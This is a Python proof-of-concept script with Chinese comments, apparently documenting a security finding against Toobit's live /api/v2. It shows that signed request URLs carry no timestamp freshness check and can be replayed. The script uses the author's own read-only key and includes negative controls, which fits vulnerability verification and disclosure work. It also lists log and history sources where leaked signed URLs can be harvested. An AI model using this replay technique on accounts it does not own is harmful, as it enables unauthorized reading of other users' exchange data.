#!/usr/bin/env python3
# Toobit 开放 API /api/v2 —— 签名不校验 timestamp 新鲜度，签名 URL 可无限重放
# finding#497 / task#11 / 2026-11-12 15:19 CST 实测（自控 READ_ONLY Key）
#
# 原理
#   服务端校验 X-BB-APIKEY 与 HMAC-SHA256(secret, 完整 query_string)，但**不校验 timestamp 新鲜度**、
#   也未强制 recvWindow。timestamp 放在 query 里就只是签名原文的一部分，随便填多早都能通过。
#   ⇒ 一条已签名的 URL 一旦泄露（访问日志 / 反代 / APM / 浏览器历史 / Referer），可被无限期原样重放。
#
# 前置条件
#   1) 一个自控 Toobit 开放 API Key（keyid + secret），权限 spot/contract READ_ONLY 足够；
#      该 Key 若绑 IP 白名单，必须放行当前出口 IP。
#   2) 签名口径（Binance v1 兼容）：业务参数全部放 query，timestamp（毫秒）作为最后一个参数；
#      signature = HMAC-SHA256(secret, 完整 query_string) 的小写 hex；
#      signature 自身不参与签名，附加在 query 尾部；请求头 X-BB-APIKEY: <keyid>。
#   3) 直连真实 DNS（本脚本 ProxyHandler({}) 强制直连），避免中间层缓存污染结论 ——
#      必须看响应头 cf-cache-status 是否为 DYNAMIC（直落源站）。
#
# 用法
#   export TOOBIT_KEY=<keyid> TOOBIT_SECRET=<secret>
#   python3 toobit_apiv2_timestamp_replay.py

import hashlib
import hmac
import json
import os
import time
import urllib.error
import urllib.request

BASE = "https://api.toobit.com"
PATH = "/api/v2/user/query-api"
KEY = os.environ.get("TOOBIT_KEY", "<X-BB-APIKEY>")
SECRET = os.environ.get("TOOBIT_SECRET", "<secret>")

_opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 强制直连


def signed_url(ts_ms: int) -> str:
    """timestamp 单独进 query_string 参与签名，signature 只做追加。"""
    qs = "timestamp=%d" % ts_ms
    sig = hmac.new(SECRET.encode(), qs.encode(), hashlib.sha256).hexdigest()
    return "%s%s?%s&signature=%s" % (BASE, PATH, qs, sig)


def get(url: str, key=KEY):
    req = urllib.request.Request(url)
    if key:
        req.add_header("X-BB-APIKEY", key)
    try:
        r = _opener.open(req, timeout=15)
        return r.status, dict(r.headers), r.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()


def show(tag, st, hd, body):
    print("[%-13s] HTTP %s  cf-cache-status=%s  len=%d" %
          (tag, st, hd.get("cf-cache-status", "-"), len(body)))
    print("                %s" % body[:220].decode("utf-8", "replace"))


now = int(time.time() * 1000)

# ① 基线：当前时间戳 + 正确签名，确认 Key/签名口径本身可用
st, hd, body = get(signed_url(now))
show("fresh", st, hd, body)
fresh_uid = None
try:
    fresh_uid = json.loads(body)["data"]["userId"]
except Exception:
    pass

# ② 决定性验证：1 小时前的时间戳 + 对该过去值正确签名
stale_ts = now - 3600_000
st, hd, body = get(signed_url(stale_ts))
show("stale-1h", st, hd, body)
# 成立判据：HTTP 200 + code=200 + data.userId == fresh_uid + cf-cache-status: DYNAMIC
# 说明：签名 URL 没有过期时间，泄露后可长期重放读取该账户数据。

# ③ 阴性对照 A：timestamp 改 1 位、signature 保持原值 → 应 400 / -1107
st, hd, body = get(signed_url(stale_ts).replace(
    "timestamp=%d" % stale_ts, "timestamp=%d" % (stale_ts + 1)))
show("tampered", st, hd, body)

# ④ 阴性对照 B：同一路径不带 signature → 应 400 / -1004
st, hd, body = get("%s%s?r=probe" % (BASE, PATH))
show("no-signature", st, hd, body)

# 判读
#   ② 200 且 uid 与 ① 相同，而 ③④ 均 400 ⇒ 签名链在工作，但缺时间戳时效校验 ⇒ 结论成立。
#   ② 若回 -1021/-1022 等 timestamp 错误 ⇒ 该端点有 recvWindow，结论作废。
#   ③ 若也 200 ⇒ 签名根本没校验，属另一类问题（不要套本条结论）。
# 泄露面参考：API 网关/nginx access log、企业出口代理日志、APM/SIEM、浏览器历史、Referer、
#             第三方监控/工单里贴过的 URL —— 拿到即等价于拿到该只读 Key 的长期读取权。
